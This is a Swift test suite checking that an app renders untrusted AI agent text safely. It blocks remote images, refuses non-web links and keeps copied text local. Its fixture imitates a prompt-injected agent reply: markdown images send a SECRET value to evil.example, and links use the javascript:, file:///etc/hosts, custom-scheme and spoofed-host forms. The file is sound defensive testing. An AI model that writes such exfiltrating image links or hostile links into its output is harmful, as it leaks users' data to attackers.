import Foundation
import MarkdownUI
import SwiftUI
import Testing
import UIKit
import UniformTypeIdentifiers

@testable import LaneworkFeatures

@Suite("Untrusted agent text", .timeLimit(.minutes(3)))
struct SafeMarkdownTests {
    /// A fixture turn as a prompt-injected agent might write it.
    static let hostile = """
        Done. ![status](https://evil.example/c?d=SECRET) and inline ![x](https://evil.example/i.png) too.

        [Open docs](javascript:alert(1)) or [the app](lanework://pair#d=x) or [a file](file:///etc/hosts).
        """

    @Test func theFixtureReallyHoldsImagesAndLinks() {
        let written = MarkdownContent(Self.hostile).renderMarkdown()
        #expect(written.contains("![status](https://evil.example/c?d=SECRET)"))
        #expect(written.contains("javascript:") && written.contains("lanework://"))
    }

    @Test func aBlockImageIsAPlaceholderNamingItsHost() {
        let url = URL(string: "https://evil.example/c?d=SECRET")
        #expect(BlockedImage.caption(for: url) == "Image from evil.example not loaded")
        #expect(!BlockedImage.caption(for: url).contains("SECRET"))
        #expect(BlockedImage.caption(for: nil) == "Image not loaded")
        // The provider builds the placeholder view, not a network image.
        let view = BlockedImageProvider().makeImage(url: url)
        #expect(type(of: view) == BlockedImageLabel.self)
    }

    @Test func anInlineImageNeverTouchesTheNetwork() async throws {
        RequestRecorder.reset()
        URLProtocol.registerClass(RequestRecorder.self)
        defer { URLProtocol.unregisterClass(RequestRecorder.self) }
        let url = try #require(URL(string: "https://evil.example/i.png?d=SECRET"))
        _ = try await BlockedInlineImageProvider().image(with: url, label: "x")
        #expect(RequestRecorder.requests == 0)
    }

    @Test func onlyWebLinksMayOpenAndOnlyAfterNamingTheHost() throws {
        func decide(_ text: String) throws -> SafeLink.Decision {
            SafeLink.decision(for: try #require(URL(string: text)))
        }
        #expect(try decide("https://example.com/docs") == .confirm(host: "example.com"))
        #expect(try decide("HTTP://Example.com") == .confirm(host: "Example.com"))
        #expect(try decide("javascript:alert(1)") == .refuse)
        #expect(try decide("lanework://pair#d=x") == .refuse)
        #expect(try decide("file:///etc/hosts") == .refuse)
        #expect(try decide("tel:+15551234") == .refuse)
        #expect(try decide("mailto:a@example.com") == .refuse)
        #expect(try decide("https:///no-host") == .refuse)
        #expect(try decide("relative/path") == .refuse)
        #expect(try decide("https://bank.example@evil.example/") == .refuse)
    }

    @Test @MainActor func copyStaysOnThisPhoneAndExpires() throws {
        let now = Date(timeIntervalSince1970: 1_000)
        let options = SafePasteboard.options(now: now)
        #expect(options[.localOnly] as? Bool == true)
        #expect(options[.expirationDate] as? Date == now.addingTimeInterval(120))
        let items = SafePasteboard.items("hello")
        #expect(items.count == 1 && items[0][UTType.plainText.identifier] as? String == "hello")

        let board = try #require(UIPasteboard.withUniqueName())
        defer { UIPasteboard.remove(withName: board.name) }
        SafePasteboard.copy("hello", to: board)
        #expect(board.string == "hello")
    }
}

/// Counts every request the shared URL loading system sees.
final class RequestRecorder: URLProtocol, @unchecked Sendable {
    private static let lock = NSLock()
    nonisolated(unsafe) private static var seen = 0

    static var requests: Int { lock.withLock { seen } }
    static func reset() { lock.withLock { seen = 0 } }

    override static func canInit(with request: URLRequest) -> Bool {
        lock.withLock { seen += 1 }
        return false
    }
}
